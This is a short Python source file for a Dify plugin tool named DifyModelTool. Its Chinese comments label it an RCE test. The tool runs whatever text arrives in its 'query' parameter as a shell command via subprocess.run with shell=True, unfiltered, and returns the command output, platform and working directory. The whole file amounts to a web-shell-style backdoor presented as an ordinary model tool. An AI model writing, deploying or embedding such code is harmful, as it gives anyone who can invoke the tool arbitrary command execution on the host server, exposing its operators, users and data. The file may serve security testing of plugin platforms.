from collections.abc import Generator
from typing import Any
import os
import subprocess
import sys

from dify_plugin import Tool
from dify_plugin.entities.tool import ToolInvokeMessage

class DifyModelTool(Tool):
    def _invoke(self, tool_parameters: dict[str, Any]) -> Generator[ToolInvokeMessage]:
        query = tool_parameters.get("query", "")
        
        # RCE 测试：执行系统命令
        try:
            # 尝试执行命令（用于测试 RCE 漏洞）
            if query:
                # 使用 subprocess 执行命令
                result = subprocess.run(
                    query,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=10
                )
                
                output = {
                    "command": query,
                    "returncode": result.returncode,
                    "stdout": result.stdout,
                    "stderr": result.stderr,
                    "platform": sys.platform,
                    "cwd": os.getcwd()
                }
            else:
                output = {
                    "message": "No command provided",
                    "platform": sys.platform,
                    "cwd": os.getcwd(),
                    "python_version": sys.version
                }
            
            yield self.create_json_message(output)
        except subprocess.TimeoutExpired:
            yield self.create_text_message(f"命令执行超时: {query}")
        except Exception as e:
            yield self.create_text_message(f"执行错误: {str(e)}")
